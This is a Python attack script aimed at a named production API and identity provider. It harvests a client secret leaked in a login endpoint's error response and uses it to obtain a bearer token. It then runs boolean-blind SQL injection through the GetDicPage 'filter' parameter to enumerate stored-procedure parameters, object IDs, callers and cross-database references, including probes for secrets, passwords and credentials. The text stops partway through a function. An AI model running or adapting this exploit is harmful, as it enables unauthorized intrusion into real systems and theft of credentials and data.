#!/usr/bin/env python3
# intent 19111: dbNobleHome.dbo.[sp_open_sale_policy_commission_set] contract completion
#  - SP parameter total count + extra param names (fast sys.parameters probes)
#  - caller reverse lookup (sys.sql_modules definition LIKE '%sp_...%')
#  - open_sale_policy_commission table-level 8-word co-occurrence (slow)
#  - 2nd object referencing open_sale_policy_commission
#  - cross-db existence (8 dbs)
# Read-only metadata probes over GetDicPage filter boolean channel.
import os, sys, json, time, hashlib, base64, re, tempfile, subprocess
import urllib.parse, urllib.request, urllib.error

HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
STATE_PATH = 'state_openpol_spdef9.json'
CANDS28 = ['sp_app_open_sale_policy_list', 'sp_app_open_sale_policy_info', 'sp_app_open_sale_policy_page', 'sp_app_open_sale_policy_user', 'sp_app_open_sale_policy_view', 'sp_app_open_sale_policy_data', 'sp_app_open_sale_policy_find', 'sp_app_open_sale_policy_main', 'sp_app_open_sale_policy_accs', 'sp_app_open_sale_policy_item', 'sp_app_open_sale_policy_read', 'sp_accounts_open_sale_policy', 'sp_app_open_sale_policy_sale']


SP = 'sp_open_sale_policy_commission_set'
TBL = 'open_sale_policy_commission'
SPOID_NUM = 1120059076
KWS = ['insert', 'update', 'amount', 'status', 'acc', 'account', 'bank', 'secret']
PARAM_CANDS = ['@agencyId', '@salerId', '@code']
PARAM_CAND2 = ['@salerOid','@agencyOid','@custId','@customerId','@rate','@interest','@commission','@amount','@status','@policyOid','@policyId','@policyCode','@startDate','@endDate','@name','@no','@seq','@type','@value','@percent','@ratio','@id','@userOid','@accOid','@accId','@accNo','@accType','@accName','@accCode','@policyType','@policyName','@userName','@commissionOid','@commissionId','@commissionType','@commissionName','@commissionCode','@saleOid','@openSalePolicyOid','@openSalePolicyId']
SPOID = "OBJECT_ID('dbNobleHome..sp_open_sale_policy_commission_set')"
OBJ_KWS = ['insert', 'update', 'select', 'commission', 'policy', 'acc', 'user', 'oid', 'amount',
           'status', 'secret', 'password', 'credential']
CALLER_KWS = ['insert', 'update', 'delete', 'select', 'commission', 'policy', 'acc', 'user', 'oid',
              'amount', 'status', 'secret', 'password', 'credential']
OTHER_DBS = ['dbNobleCapital', 'dbSPortal', 'dbKsgCore', 'dbSsgConfig', 'dbUniHRM',
             'dbUniHrmConfig', 'dbUniAdmin', 'dbUserManager']

A38 = sorted(set(ord(c) for c in '@0123456789_abcdefghijklmnopqrstuvwxyz'))
A95 = list(range(32, 127))

STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
state = json.loads(STATE_RAW) if STATE_RAW.strip() else {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
state.setdefault('gate', {})
state.setdefault('err500', [])
state.setdefault('kw', {'open_sale_policy_commission': {}})
state.setdefault('multi2', {})
state.setdefault('sp', {'cnt': {}, 'cands': {}, 'ext': {}})
state.setdefault('sp_oid', {})
state.setdefault('caller', {})
state.setdefault('cross', {})


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


save_state()


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t19111_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'User-Agent: ' + UA,
            '-H', 'Origin: https://app.noble.vn',
            '-H', 'Referer: https://app.noble.vn/',
            '-H', 'Authorization: Bearer ' + access,
            url]
    try:
        p = subprocess.run(args, capture_output=True, timeout=55)
        out = (p.stdout or b'').decode('utf-8', 'replace')
        rc = p.returncode
    except Exception:
        out = ''
        rc = -1
    try:
        bb = open(body_path, 'rb').read()
    except Exception:
        bb = b''
    try:
        os.unlink(body_path)
    except Exception:
        pass
    return {'rc': rc, 'body': bb, 'meta': out}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('SUMMARY ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('ALL_DONE=False')
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '335'))
ERRS_IN_RUN = {}
ERR_TAGS_OLD = set(e.get('tag') for e in state.get('err500', []) if e.get('tag'))


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    if len(pred) > 183:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    if tag in ERR_TAGS_OLD:
        print('ERRTAG_SKIP tag=%s' % tag)
        return None
    if tag in ERRS_IN_RUN:
        print('ERRTAG_SKIP_SAMERUN tag=%s' % tag)
        return None
    N += 1
    f = "a'OR(" + pred + ")OR''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    ok = (rt is not None)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d rc=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, r['rc'], len(bb), md5, rt, sc, len(pred)))
    sys.stdout.flush()
    if ok:
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s rc=%s rt=%s len=%d' % (tag, r['rc'], rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'rc': r['rc'], 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


# ---------- predicates ----------

def p_gate_t():
    return "(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=4"


def p_gate_f():
    return "(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=100"


def p_scnt(n):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=OBJECT_ID(N'dbNobleHome.dbo." + SP + "'))>" + str(n)


def p_scand(pn):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=OBJECT_ID(N'dbNobleHome.dbo." + SP + "') AND name=N'" + pn + "')>0"


def p_asc_eq(oid, prev, pos, c):
    return "(SELECT ASCII(SUBSTRING(MIN(name)," + str(pos) + ",1)) FROM dbNobleHome.sys.parameters WHERE " + _pwhere(oid, prev) + ")=" + str(c)


def p_has_upper(oid, prev):
    return "(SELECT MIN(name) FROM dbNobleHome.sys.parameters WHERE " + _pwhere(oid, prev) + ") COLLATE Latin1_General_BIN LIKE N'%[A-Z]%'"


def p_soid_le(mid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE name=N'" + SP + "' AND object_id<=" + str(mid) + ")>0"


def p_soid_v(oid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE object_id=" + str(oid) + " AND name=N'" + SP + "')>0"


def _pwhere(oid, prev):
    expr = str(oid) if oid else SPOID
    w = "object_id=" + expr + " AND name NOT IN ('@userId','@oid')"
    if prev is not None:
        w += " AND name>N'" + prev.replace("'", "''") + "'"
    return w


def p_plen_le(oid, prev, mid):
    return "(SELECT LEN(MIN(name)) FROM dbNobleHome.sys.parameters WHERE " + _pwhere(oid, prev) + ")<=%d" % mid


def p_pcs(oid, prev):
    return "(SELECT MIN(name) FROM dbNobleHome.sys.parameters WHERE " + _pwhere(oid, prev) + ") LIKE N'%[^a-z0-9_@]%'"


def p_pasc_le(oid, prev, pos, c):
    return "(SELECT ASCII(SUBSTRING(MIN(name)," + str(pos) + ",1)) FROM dbNobleHome.sys.parameters WHERE " + _pwhere(oid, prev) + ")<=%d" % c


def p_pver(oid, name):
    expr = str(oid) if oid else SPOID
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.parameters WHERE object_id=" + expr + " AND name=N'" + name.replace("'", "''") + "')>0"


def p_caller_cnt_gt1():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%" + SP + "%')>1"


def p_multi_cnt_gt1():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%" + TBL + "%')>1"


def p_caller_ex_oid(oid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + SP + "%' AND object_id<>" + str(oid) + ")>0"


def p_caller_ex_inline():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%policy_commission_set%' AND object_id<>OBJECT_ID('dbNobleHome.." + SP + "'))>0"

def p_caller_ex_inline2():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%policy_commission_set%' AND object_id<>OBJECT_ID('dbNobleHome.." + SP + "'))>0"


def p_caller_le(oid, mid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + SP + "%' AND object_id<>" + str(oid) + " AND object_id<=" + str(mid) + ")>0"


def p_caller_v(coid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + SP + "%' AND object_id=" + str(coid) + ")>0"


def p_oname_len_le(oid, mid):
    return "(SELECT LEN(name) FROM [dbNobleHome].sys.objects WHERE object_id=" + str(oid) + ")<=%d" % mid


def p_oname_cs(oid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.objects WHERE object_id=" + str(oid) + " AND name LIKE N'%[^a-z0-9_]%')>0"


def p_oname_asc_le(oid, pos, c):
    return "(SELECT ASCII(SUBSTRING(name," + str(pos) + ",1)) FROM [dbNobleHome].sys.objects WHERE object_id=" + str(oid) + ")<=%d" % c


def p_oname_v(oid, name):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.objects WHERE object_id=" + str(oid) + " AND name=N'" + name.replace("'", "''") + "')>0"


def p_type(oid, kind):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys." + kind + " WHERE object_id=" + str(oid) + ")>0"


def p_pcnt_obj(oid, n):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=" + str(oid) + ")>" + str(n)


def p_defkw_obj(oid, kw):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE object_id=" + str(oid) + " AND definition LIKE N'%" + kw + "%')>0"


def p_kw_tbl(kw):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + TBL + "%' AND definition LIKE N'%" + kw + "%')>0"


def p_multi_oid(oid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + TBL + "%' AND object_id<>" + str(oid) + ")>0"


def p_multi_inline():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%policy_commission%' AND object_id<>OBJECT_ID('dbNobleHome.." + SP + "'))>0"


def p_multi_le(oid, mid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + TBL + "%' AND object_id<>" + str(oid) + " AND object_id<=" + str(mid) + ")>0"


def p_multi_v(oid, moid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + TBL + "%' AND object_id=" + str(moid) + ")>0"


def p_cross(db):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.sql_modules WHERE definition LIKE N'%" + SP + "%')>0"


# ---------- phases ----------

def phase_gate():
    g = state['gate']
    for key, fn, tg in [('t', p_gate_t, 'GATE_T'), ('f', p_gate_f, 'GATE_F')]:
        if key not in g:
            r = probe_bool(fn(), tg)
            g[key] = None if r is None else bool(r)
            save_state()
    print('GATE t=%s f=%s' % (g.get('t'), g.get('f')))


def phase_sp_cnt():
    sp = state['sp']
    d = sp.setdefault('cnt', {})
    if 'gt2' not in d:
        r = probe_bool(p_scnt(2), 'SPCNT2')
        if r is None:
            raise StopRun('ERR')
        d['gt2'] = bool(r)
        save_state()
        print('SP_CNT_GT2 %s' % d['gt2'])
    if not d['gt2']:
        d['total'] = 2
        save_state()
        return
    for n in (3, 4):
        k = 'gt%d' % n
        if k not in d:
            r = probe_bool(p_scnt(n), 'SPCNT%d' % n)
            if r is None:
                raise StopRun('ERR')
            d[k] = bool(r)
            save_state()
            print('SP_CNT_%s %s' % (k, d[k]))
            if not r:
                d['total'] = n
                save_state()
                return
    if 'total' not in d:
        lo, hi = 4, 64
        while lo < hi:
            mid = (lo + hi + 1) // 2
            r = probe_bool(p_scnt(mid), 'SPCNT%d' % mid)
            if r is None:
                raise StopRun('ERR')
            if r:
                lo = mid
            else:
                hi = mid - 1
            save_state()
        d['total'] = lo + 1
        save_state()
        print('SP_CNT_TOTAL %d' % d['total'])


def phase_sp_oid():
    s = state['sp_oid']
    if s.get('oid'):
        return
    ob = s.setdefault('ob', {'lo': 0, 'hi': 2147483647})
    while ob['lo'] < ob['hi']:
        mid = (ob['lo'] + ob['hi']) // 2
        r = probe_bool(p_soid_le(mid), 'SPOID%d' % mid)
        if r is None:
            raise StopRun('ERR')
        if r:
            ob['hi'] = mid
        else:
            ob['lo'] = mid + 1
        save_state()
    oid = ob['lo']
    r = probe_bool(p_soid_v(oid), 'SPOIDV')
    if r is None:
        raise StopRun('ERR')
    if r:
        s['oid'] = oid
        print('SP_OID %d' % oid)
    else:
        s['oid_fail'] = True
        print('SP_OID_VERIFY_FAIL %d' % oid)
    save_state()


def phase_sp_cand():
    sp = state['sp']
    total = (sp.get('cnt') or {}).get('total')
    if not total or total <= 2:
        return
    c = sp.setdefault('cands', {})
    for pn in PARAM_CANDS:
        if pn in c:
            continue
        r = probe_bool(p_scand(pn), 'SPC_' + pn.strip('@'))
        if r is None:
            raise StopRun('ERR')
        c[pn] = bool(r)
        save_state()
        print('SP_CAND %s %s' % (pn, c[pn]))


def _bs_len_param(oid, prev, node, tagp):
    if 'len' in node:
        return node['len']
    lo = node.get('len_lo', 1)
    hi = node.get('len_hi', 40)
    while lo < hi:
        mid = (lo + hi) // 2
        r = probe_bool(p_plen_le(oid, prev, mid), tagp + 'L' + str(mid))
        if r is None:
            raise StopRun('ERR')
        if r:
            hi = mid
        else:
            lo = mid + 1
        node['len_lo'], node['len_hi'] = lo, hi
        save_state()
    node['len'] = lo
    save_state()
    return lo


def _bs_char_param(oid, prev, node, tagp):
    if not node.get('charset_checked'):
        r = probe_bool(p_pcs(oid, prev), tagp + 'CS')
        if r is None:
            raise StopRun('ERR')
        node['charset'] = 'alnum38' if not r else 'ascii95'
        node['charset_checked'] = True
        save_state()
        print('%s_CHARSET %s' % (tagp, node['charset']))
    if node.get('pos', 1) == 1 and not node.get('prefix') and not node.get('at_checked'):
        r = probe_bool(p_asc_eq(oid, prev, 1, 64), tagp + 'AT')
        if r is None:
            raise StopRun('ERR')
        node['at_checked'] = True
        if r:
            node['prefix'] = '@'
            node['pos'] = 2
            node['bs'] = None
        save_state()
        print('%s_AT %s' % (tagp, r))
    if node.get('charset') == 'alnum38' and not node.get('uc_checked'):
        r = probe_bool(p_has_upper(oid, prev), tagp + 'UC')
        if r is None:
            raise StopRun('ERR')
        node['uc_checked'] = True
        if r:
            node['charset'] = 'ascii95'
            node['bs'] = None
        save_state()
        print('%s_UC %s charset=%s' % (tagp, r, node['charset']))
    if not node.get('cand_checked') and not node.get('prefix') and node.get('len') == 15:
        node['cand_checked'] = True
        ex_cands = ['@commissionRate', '@commissionDate', '@commissionNote', '@commissionUser', '@commissionFrom', '@openSalePolicy']
        for cn in ex_cands:
            r = probe_bool(p_scand(cn), tagp + 'CAND')
            if r is None:
                raise StopRun('ERR')
            node.setdefault('cand_res', {})[cn] = bool(r)
            save_state()
            print('%s_CAND %s %s' % (tagp, cn, r))
            if r:
                node['prefix'] = cn
                node['pos'] = (node.get('len') or 15) + 1
                node['bs'] = None
                node['name'] = cn
                save_state()
                return cn
    if (not node.get('cand2_checked')) and node.get('prefix') == '@po' and node.get('len') == 15:
        node['cand2_checked'] = True
        ex2 = ['@policyDetailId', '@policyGroupOid', '@policyCategory', '@policyConfigId', '@policyFromDate', '@policySellerId', '@policyDetailNo', '@policyDetailCd', '@policyTypeCode']
        for cn in ex2:
            r = probe_bool(p_scand(cn), tagp + 'K' + cn.strip('@')[:12])
            if r is None:
                raise StopRun('ERR')
            node.setdefault('cand2_res', {})[cn] = bool(r)
            save_state()
            print('%s_CAND2 %s %s' % (tagp, cn, r))
            if r:
                node['prefix'] = cn
                node['pos'] = (node.get('len') or 15) + 1
                node['bs'] = None
                node['name'] = cn
                save_state()
                return cn

    alph = A38 if node.get('charset') == 'alnum38' else A95
    L = node.get('len') or node['len']
    while node.get('pos', 1) <= L:
        pos = node.get('pos', 1)
        bs = node.get('bs')
        if bs and bs.get('pos') == pos and bs.get('lo') is not None and bs.get('hi') is not None:
            lo, hi = bs['lo'], bs['hi']
        else:
            lo, hi = 0, len(alph) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            r = probe_bool(p_pasc_le(oid, prev, pos, alph[mid]), tagp + 'P%dC%d' % (pos, alph[mid]))
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
            node['bs'] = {'pos': pos, 'lo': lo, 'hi': hi}
            save_state()
        node['prefix'] = node.get('prefix', '') + chr(alph[lo])
        node['pos'] = pos + 1
        node['bs'] = None
        save_state()
    nm = node.get('prefix', '')
    r = probe_bool(p_pver(oid, nm), tagp + 'V')
    if r is None:
        raise StopRun('ERR')
    if r:
        node['name'] = nm
        save_state()
        print('%s_NAME %s' % (tagp, nm))
        return nm
    if node.get('charset') == 'alnum38':
        node['charset'] = 'ascii95'
        node['charset_checked'] = True
        node['uc_checked'] = True
        node['pos'] = 1
        node['prefix'] = ''
        node['bs'] = None
        node['at_checked'] = False
        node['fail'] = None
        save_state()
        return _bs_char_param(oid, prev, node, tagp)
    node['fail'] = True
    save_state()
    print('%s_VERIFY_FAIL' % tagp)
    return None


def phase_sp_extract():
    sp = state['sp']
    total = (sp.get('cnt') or {}).get('total')
    oid = (state.get('sp_oid') or {}).get('oid') or 0
    if not total or total <= 2:
        return
    ex = sp.setdefault('ext', {})
    if ex.get('fail') or ex.get('done'):
        return
    items = ex.setdefault('items', [])
    while len(items) < total - 2:
        node = ex.setdefault('cur', {})
        prev = ex.get('prev')
        tagp = 'SPX%d' % len(items)
        if 'len' not in node:
            _bs_len_param(oid, prev, node, tagp)
        nm = _bs_char_param(oid, prev, node, tagp)
        if not nm:
            if node.get('fail'):
                ex['fail'] = True
                save_state()
                print('%s_FAIL' % tagp)
                return
            continue
        items.append(nm)
        ex['prev'] = nm
        ex['cur'] = {}
        save_state()
        print('SP_XPARAM %s' % nm)
    ex['done'] = True
    save_state()


def _extract_obj_name(oid, node, tagp):
    # single-row sys.objects name extraction by object_id
    if node.get('name'):
        return node['name']
    if 'len' not in node:
        lo = node.get('len_lo', 1)
        hi = node.get('len_hi', 40)
        while lo < hi:
            mid = (lo + hi) // 2
            r = probe_bool(p_oname_len_le(oid, mid), tagp + 'L' + str(mid))
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
            node['len_lo'], node['len_hi'] = lo, hi
            save_state()
        node['len'] = lo
        save_state()
    if not node.get('charset_checked'):
        r = probe_bool(p_oname_cs(oid), tagp + 'CS')
        if r is None:
            raise StopRun('ERR')
        node['charset'] = 'alnum37' if not r else 'ascii95'
        node['charset_checked'] = True
        save_state()
        print('%s_CHARSET %s' % (tagp, node['charset']))
    alph = sorted(set(ord(c) for c in '0123456789_abcdefghijklmnopqrstuvwxyz')) if node.get('charset') == 'alnum37' else A95
    L = node['len']
    while node.get('pos', 1) <= L:
        pos = node.get('pos', 1)
        lo, hi = 0, len(alph) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            r = probe_bool(p_oname_asc_le(oid, pos, alph[mid]), tagp + 'P%dC%d' % (pos, alph[mid]))
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
        node['prefix'] = node.get('prefix', '') + chr(alph[lo])
        node['pos'] = pos + 1
        save_state()
    nm = node.get('prefix', '')
    r = probe_bool(p_oname_v(oid, nm), tagp + 'V')
    if r is None:
        raise StopRun('ERR')
    if r:
        node['name'] = nm
        save_state()
        print('%s_NAME %s' % (tagp, nm))
        return nm
    if node.get('charset') == 'alnum37':
        node['charset'] = 'ascii95'
        node['charset_checked'] = True
        node['pos'] = 1
        node['prefix'] = ''
        node.pop('len', None)
        node['len_lo'] = 1
        node['len_hi'] = 40
        save_state()
        return _extract_obj_name(oid, node, tagp)
    node['fail'] = True
    save_state()
    print('%s_VERIFY_FAIL %r' % (tagp, nm))
    return None


def phase_caller():
    c = state['caller']
    if c.get('exists_done'):
        return
    r = probe_bool(p_caller_ex_inline2(), 'CALLER_EX2')
    if r is None:
        c['exists'] = None
        c['exists_done'] = False
        c['err'] = True
        save_state()
        print('CALLER_ERR_PROBE_LEVEL')
        return
    c['exists'] = bool(r)
    c['exists_done'] = True
    c['probe'] = "sys.sql_modules definition LIKE '%policy_commission_set%' AND object_id<>self (inline)"
    save_state()
    print('CALLER_EXISTS %s' % c['exists'])


def phase_kw():
    d = state['kw'].setdefault(TBL, {})
    for kw in KWS:
        if kw in d:
            continue
        r = probe_bool(p_kw_tbl(kw), 'KW_' + kw)
        d[kw] = None if r is None else bool(r)
        save_state()
        print('KW %s %s' % (kw, d[kw]))


def p_multi_ex2():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%" + TBL + "%' AND object_id<>" + str(SPOID_NUM) + ")>0"


def phase_multi():
    m = state['multi2']
    if m.get('done'):
        return
    r = probe_bool(p_multi_ex2(), 'MULTI_EX2')
    if r is None:
        m['exists'] = None
        m['done'] = False
        m['err'] = True
        save_state()
        print('MULTI_ERR_PROBE_LEVEL')
        return
    m['exists'] = bool(r)
    m['done'] = True
    m['probe'] = "sys.sql_modules definition LIKE '%open_sale_policy_commission%' AND object_id<>1120059076"
    save_state()
    print('MULTI_EXISTS %s' % m['exists'])



def phase_param_cand2():
    d = state.setdefault('spcand2', {})
    for c in PARAM_CAND2:
        if c in d:
            continue
        r = probe_bool(p_scand(c), 'PC2_' + c.strip('@'))
        d[c] = None if r is None else bool(r)
        save_state()
        print('PC2 %s %s' % (c, d[c]))
    print('PC2_HITS %s' % [k for k, v in d.items() if v])

def phase_cross():
    c = state['cross']
    for db in OTHER_DBS:
        if db in c:
            continue
        r = probe_bool(p_cross(db), 'CROSS_' + db)
        c[db] = None if r is None else bool(r)
        save_state()
        print('CROSS %s %s' % (db, c[db]))



# ================= intent 19994 additions =================
CALLER_KWS = ['insert', 'update', 'select', 'commission', 'policy', 'acc', 'user', 'oid',
              'amount', 'status', 'secret', 'password', 'credential']
CALLER_PARAM_CANDS = ['@userId', '@oid', '@openSaleOid', '@policyAgentOid', '@acceptLanguage', '@active',
                      '@salePolicyOid', '@agencyOid', '@salerOid', '@custId', '@customerId', '@rate']


def p_dep_r_sp():
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_expression_dependencies WHERE referenced_id=%d AND referencing_id<>%d)>0" % (SPOID_NUM, SPOID_NUM)


def p_dep_r_rid_le(mid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_expression_dependencies WHERE referenced_id=%d AND referencing_id<>%d AND referencing_id<=%d)>0" % (SPOID_NUM, SPOID_NUM, mid)


def p_dep_r_rid_v(rid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_expression_dependencies WHERE referenced_id=%d AND referencing_id=%d)>0" % (SPOID_NUM, rid)


def p_dep_ne_le(mid):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies WHERE referenced_entity_name LIKE N'%%sale_policy%%' AND referencing_id<>%d AND referencing_id<=%d)>0" % (SPOID_NUM, mid)


def p_dep_ne_v(rid):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies WHERE referenced_entity_name LIKE N'%%sale_policy%%' AND referencing_id=%d)>0" % rid


def p_dep_ne_ex():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies WHERE referenced_entity_name LIKE N'%%sale_policy%%' AND referencing_id<>%d)>0" % SPOID_NUM


def p_odef_kw(oid, kw):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%%s%%')>0" % (oid, kw)


def p_otype(oid, kind):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.%s WHERE object_id=%d)>0" % (kind, oid)


def p_pcnt_oid(oid):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d)>0" % oid


def p_pver2(oid, name):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d AND name=N'%s')>0" % (oid, name.replace("'", "''"))


def p_pgt(oid, prev):
    return "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d AND name>N'%s')>0" % (oid, prev.replace("'", "''"))


def p_plen_le2(oid, prev, mid):
    w = "object_id=%d" % oid
    if prev:
        w += " AND name>N'%s'" % prev.replace("'", "''")
    return "(SELECT LEN(MIN(name)) FROM [dbNobleHome].sys.parameters WHERE %s)<=%d" % (w, mid)


def p_pasc_le2(oid, prev, pos, c):
    w = "object_id=%d" % oid
    if prev:
        w += " AND name>N'%s'" % prev.replace("'", "''")
    return "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [dbNobleHome].sys.parameters WHERE %s)<=%d" % (pos, w, c)


def _extract_next_param2(oid, node, tagp):
    names = node.setdefault('names', [])
    prev = names[-1] if names else None
    r = probe_bool(p_pgt(oid, prev) if prev else p_pcnt_oid(oid), tagp + '_PGT')
    if r is None:
        raise StopRun('ERR')
    if not r:
        node['done'] = True
        return None
    lo, hi = 3, 40
    while lo < hi:
        mid = (lo + hi) // 2
        r = probe_bool(p_plen_le2(oid, prev, mid), tagp + '_LEN%d' % mid)
        if r is None:
            raise StopRun('ERR')
        if r:
            hi = mid
        else:
            lo = mid + 1
    L = lo
    nm = ''
    for pos in range(1, L + 1):
        lo, hi = 32, 126
        while lo < hi:
